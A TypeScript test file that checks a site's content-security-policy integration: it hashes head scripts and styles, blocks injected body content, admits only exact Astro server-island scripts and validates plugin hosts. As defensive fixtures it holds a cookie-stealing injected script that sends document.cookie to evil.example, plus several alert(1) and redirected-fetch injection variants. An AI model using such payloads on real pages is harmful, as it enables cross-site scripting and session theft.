import { createHash } from 'node:crypto'
import { renderServerIslandRuntime } from 'astro/runtime/server/render/server-islands.js'
import { describe, expect, it } from 'vitest'
import { ContentSource } from '@shadestack/core/schema'
import { CONTENT_SOURCE, contentSecurity, inlineAsset, inlineScriptHashes, inlineStyleHashes, pageContentSources, previewPolicy, sitePolicy, styleAttributeHashes, withContentSecurity } from '../../src/integrations/content-security.ts'

const sha = (text: string) => `'sha256-${createHash('sha256').update(text).digest('base64')}'`
const options = { accountApiUrl: 'https://admin.example/' }
/** A page whose head holds `head` and whose body holds `body`, as the layout writes it. */
const page = (head: string, body = '') => `<html><head><meta charset="utf-8">${head}</head><body>${body}</body></html>`

// What Astro writes for a deferred server island (astro/dist/runtime/server/render/server-islands.js): the replacer
// once, then per island a script that fetches it, by GET or, for long props, by POST.
const replacer = /^<script>([\s\S]*)<\/script>$/.exec(renderServerIslandRuntime())![1]!
const id = '"61b34bb1-7bd0-4fc5-99d4-31310dc5495a"'
const islandGet = `const headers = new Headers({});
let response = await fetch("/_server-islands/ShadeServerIsland?e=8EBC6D16%3D&p=B51F2D%2B03&s=", { headers }).catch(() => {});replaceServerIsland(${id}, response);`
const islandPost = `let data = {
\tencryptedComponentExport: "8EBC6D16E69133E1",
\tencryptedProps: "B51F2DB73643BBEF683017D4FRNmtn/vhNjBu+InTS8Y=",
\tencryptedSlots: "",
};
const headers = new Headers({ 'Content-Type': 'application/json', ...{"x-adapter":"a"} });
let response = await fetch("/_server-islands/ShadeServerIsland", {
\tmethod: 'POST',
\tbody: JSON.stringify(data),
\theaders,
}).catch(() => {});replaceServerIsland(${id}, response);`
const island = (code: string) => `<!--[if astro]>server-island-start<![endif]--><shade-island slot="fallback"></shade-island><script type="module" data-astro-rerun data-island-id=${id}>${code}</script>`

describe('content security policy', () => {
  it('has Astro write the scripts it bundles as files, never into the page', () => {
    expect(inlineAsset('_astro/ConsentBanner.astro_astro_type_script_index_0_lang.js')).toBe(false)
    expect(inlineAsset('_astro/chunk.mjs')).toBe(false)
    expect(inlineAsset('_astro/Base.css')).toBeUndefined()
    let config: unknown
    const setup = contentSecurity(options).hooks['astro:config:setup'] as unknown as (context: { updateConfig: (value: unknown) => void }) => void
    setup({
      updateConfig: (value) => {
        config = value
      }
    })
    expect(config).toEqual({ vite: { build: { assetsInlineLimit: inlineAsset } } })
  })

  it('hashes the head\'s inline scripts that run, not structured data or script files', () => {
    const html = page('<script>count()</script><script type="module">go()</script><script type="application/ld+json">{}</script><script src="/a.js"></script>')
    expect(inlineScriptHashes(html)).toEqual([sha('count()'), sha('go()')])
  })

  it('hashes no inline script or style the body holds: content that slipped through as HTML stays blocked', () => {
    const html = page('<script>mode()</script><style>:root{}</style>', '<p>Hi</p><script>fetch(\'//evil.example/\'+document.cookie)</script><style>body{display:none}</style><p style="background:red">x</p><header></header>')
    expect(inlineScriptHashes(html)).toEqual([sha('mode()')])
    expect(inlineStyleHashes(html)).toEqual([sha(':root{}')])
    expect(styleAttributeHashes(html)).toEqual([])
    const policy = sitePolicy(html, options)
    expect(policy).toContain(`script-src 'self' 'wasm-unsafe-eval' ${sha('mode()')};`)
    expect(policy).toContain(`style-src 'self' ${sha(':root{}')};`)
    // Nothing is in the head without one.
    expect(inlineScriptHashes('<script>count()</script>')).toEqual([])
  })

  it('hashes Astro\'s own server island scripts in the body, and nothing that only looks like them', () => {
    const html = page('', `<script>${replacer}</script>${island(islandGet)}${island(islandPost)}`)
    expect(inlineScriptHashes(html)).toEqual([sha(replacer), sha(islandGet), sha(islandPost)])
    for (const lookalike of [
      `${replacer} alert(1)`,
      islandGet.replace('replaceServerIsland(', 'alert(1);replaceServerIsland('),
      islandGet.replace('"/_server-islands/', '"https://evil.example/_server-islands/'),
      islandGet.replace('{ headers }', '{ headers, credentials: \'include\' }'),
      islandPost.replace('{"x-adapter":"a"}', '{"x":alert(1)}'),
      islandGet.replace(id, '"a" + alert(1) + "b"')
    ]) {
      expect(inlineScriptHashes(page('', island(lookalike))), lookalike).toEqual([])
    }
  })

  it('hashes the head\'s style blocks, and allows no other inline style', () => {
    const html = page('<style data-shade-styles>.card{color:red}</style><style>:root{--color-primary:#171717}</style><style>.card{color:red}</style><link rel="stylesheet" href="/styles/a.css">')
    expect(inlineStyleHashes(html)).toEqual([sha('.card{color:red}'), sha(':root{--color-primary:#171717}')])
    const policy = sitePolicy(html, options)
    expect(policy).toContain(`style-src 'self' ${sha('.card{color:red}')} ${sha(':root{--color-primary:#171717}')};`)
    expect(policy).not.toContain('unsafe-inline')
    expect(sitePolicy('<p>No styles</p>', options)).toContain('style-src \'self\';')
  })

  it('allows an image\'s focal point by hash with \'unsafe-hashes\', only on a page that has one', () => {
    // A known value: sha256 of `object-position: 50% 25%`, an image's focal point.
    const focal = '\'sha256-xdnqKzXnjboNXvr37yi8NzT2JgTmqtyrc3n1Fz2oiWw=\''
    const html = page('<style>.a{}</style>', '<img src="/a.jpg" alt="" style="object-position: 50% 25%"><img src="/b.jpg" alt="" style="object-position: 50% 25%">')
    expect(styleAttributeHashes(html)).toEqual([focal])
    expect(sitePolicy(html, options)).toContain(`style-src 'self' ${sha('.a{}')} 'unsafe-hashes' ${focal};`)
    expect(sitePolicy(page('<style>.a{}</style>', '<img src="/a.jpg" alt="">'), options)).not.toContain('unsafe-hashes')
  })

  it('hashes a style attribute\'s value as the browser reads it', () => {
    const value = 'object-position: 5% 100%'
    // Either quotes or none, character references decoded, the name in any case: one value, one hash.
    const html = '<p style="object-position: 5&#37; 100%">x</p><p STYLE=\'object-position: 5% 100&#37;\'>y</p><p data-x="a > b" style = "object-position:&#x20;5% 100&#x25;">z</p>'
    expect(styleAttributeHashes(html)).toEqual([sha(value)])
    expect(styleAttributeHashes('<div style=object-position:5%></div>')).toEqual([])
    // Line breaks as the browser reads them, in blocks (a file checked out with CRLF).
    expect(inlineStyleHashes(page('<style>.a{}\r\n.b{}\r</style>'))).toEqual([sha('.a{}\n.b{}\n')])
    // Only a tag's first style counts.
    expect(styleAttributeHashes('<p style="color:red" style="object-position: 5% 100%"></p>')).toEqual([])
    // Not attributes: other attributes' values, text, comments, and what scripts and styles hold.
    expect(styleAttributeHashes('<p data-style="style=x" title=\'style="y"\'>style="z"</p><!-- <b style="object-position: 1% 1%"> --><script>"<b style=\\"object-position: 2% 2%\\">"</script><style>/* <b style="object-position: 3% 3%"> */</style><textarea style="object-position: 5% 100%"><b style="object-position: 4% 4%"></textarea>')).toEqual([sha(value)])
  })

  it('puts the policy right after the charset, once', () => {
    const html = '<html><head><meta charset="utf-8" /><title>x</title><script>count()</script></head></html>'
    const out = withContentSecurity(html, options)
    expect(out).toMatch(/^<html><head><meta charset="utf-8" \/><meta http-equiv="content-security-policy" content="[^"]+"><title>/)
    const policy = /content="([^"]+)"/.exec(out)![1]!
    expect(policy).toContain(`script-src 'self' 'wasm-unsafe-eval' ${sha('count()')}`)
    expect(policy).toContain('connect-src \'self\' https://admin.example;')
    expect(policy).not.toMatch(/script-src[^;]*unsafe-inline/)
    expect(withContentSecurity(out, options)).toBe(out)
  })

  it('lets the pages fetch islands from the island route\'s own address, its origin only (plan FK1)', () => {
    const html = '<html><head><meta charset="utf-8" /><title>x</title></head></html>'
    const policy = /content="([^"]+)"/.exec(withContentSecurity(html, { ...options, islandUrl: 'https://islands.api.example/x' }))![1]!
    expect(policy).toContain('connect-src \'self\' https://admin.example https://islands.api.example;')
  })

  it('gives the preview the same policy as a header, framed only by the admin', () => {
    const policy = previewPolicy(page('<script>bridge()</script>', '<script>injected()</script>'), { ...options, mediaBaseUrl: 'https://admin.example/uploads', adminOrigin: 'https://admin.example/admin' })
    expect(policy).toContain(`script-src 'self' 'wasm-unsafe-eval' ${sha('bridge()')};`)
    expect(policy).toContain(`img-src 'self' data: https://admin.example`)
    expect(policy).toContain(`font-src 'self' data: https://admin.example`)
    expect(policy).toMatch(/; frame-ancestors 'self' https:\/\/admin\.example$/)
    // Its styles by hash too: the canvas writes what the editor changes into constructed style sheets.
    const preview = previewPolicy(page('<style>.a{}</style>', '<img style="object-position: 50% 25%">'), { ...options, adminOrigin: 'https://admin.example' })
    expect(preview).toContain(`style-src 'self' ${sha('.a{}')} 'unsafe-hashes' ${sha('object-position: 50% 25%')};`)
    expect(preview).not.toContain('unsafe-inline')
  })

  it('adds the outside hosts of switched-on plugins, read only from the head', () => {
    const sources = '{&quot;frame&quot;:[&quot;https://maps.example.com&quot;],&quot;img&quot;:[&quot;https://tiles.example.com&quot;]}'
    const page = `<html><head><meta charset="utf-8"><meta name="shade-content-sources" content="${sources}"></head><body></body></html>`
    expect(pageContentSources(page)).toEqual({ frame: ['https://maps.example.com'], img: ['https://tiles.example.com'] })
    const policy = sitePolicy(page, options)
    expect(policy).toContain(`img-src 'self' data: https://tiles.example.com`)
    expect(policy).toContain(`frame-src 'self' https://maps.example.com`)

    // In the body (content that slipped through), or not https host names: ignored.
    expect(pageContentSources(`<html><head></head><body><meta name="shade-content-sources" content="${sources}"></body></html>`)).toEqual({})
    expect(pageContentSources('<html><head><meta name="shade-content-sources" content="{&quot;script&quot;:[&quot;*&quot;]}"></head></html>')).toEqual({})
  })

  it('accepts the same outside hosts as the plugin loader', () => {
    for (const source of ['https://maps.example.com', 'https://*.example.com', 'https://a.example.com:8443', 'http://a.example.com', 'https://a.example.com/x', 'https://*', '*', 'https://localhost']) {
      expect(CONTENT_SOURCE.test(source)).toBe(ContentSource.safeParse(source).success)
    }
  })
})
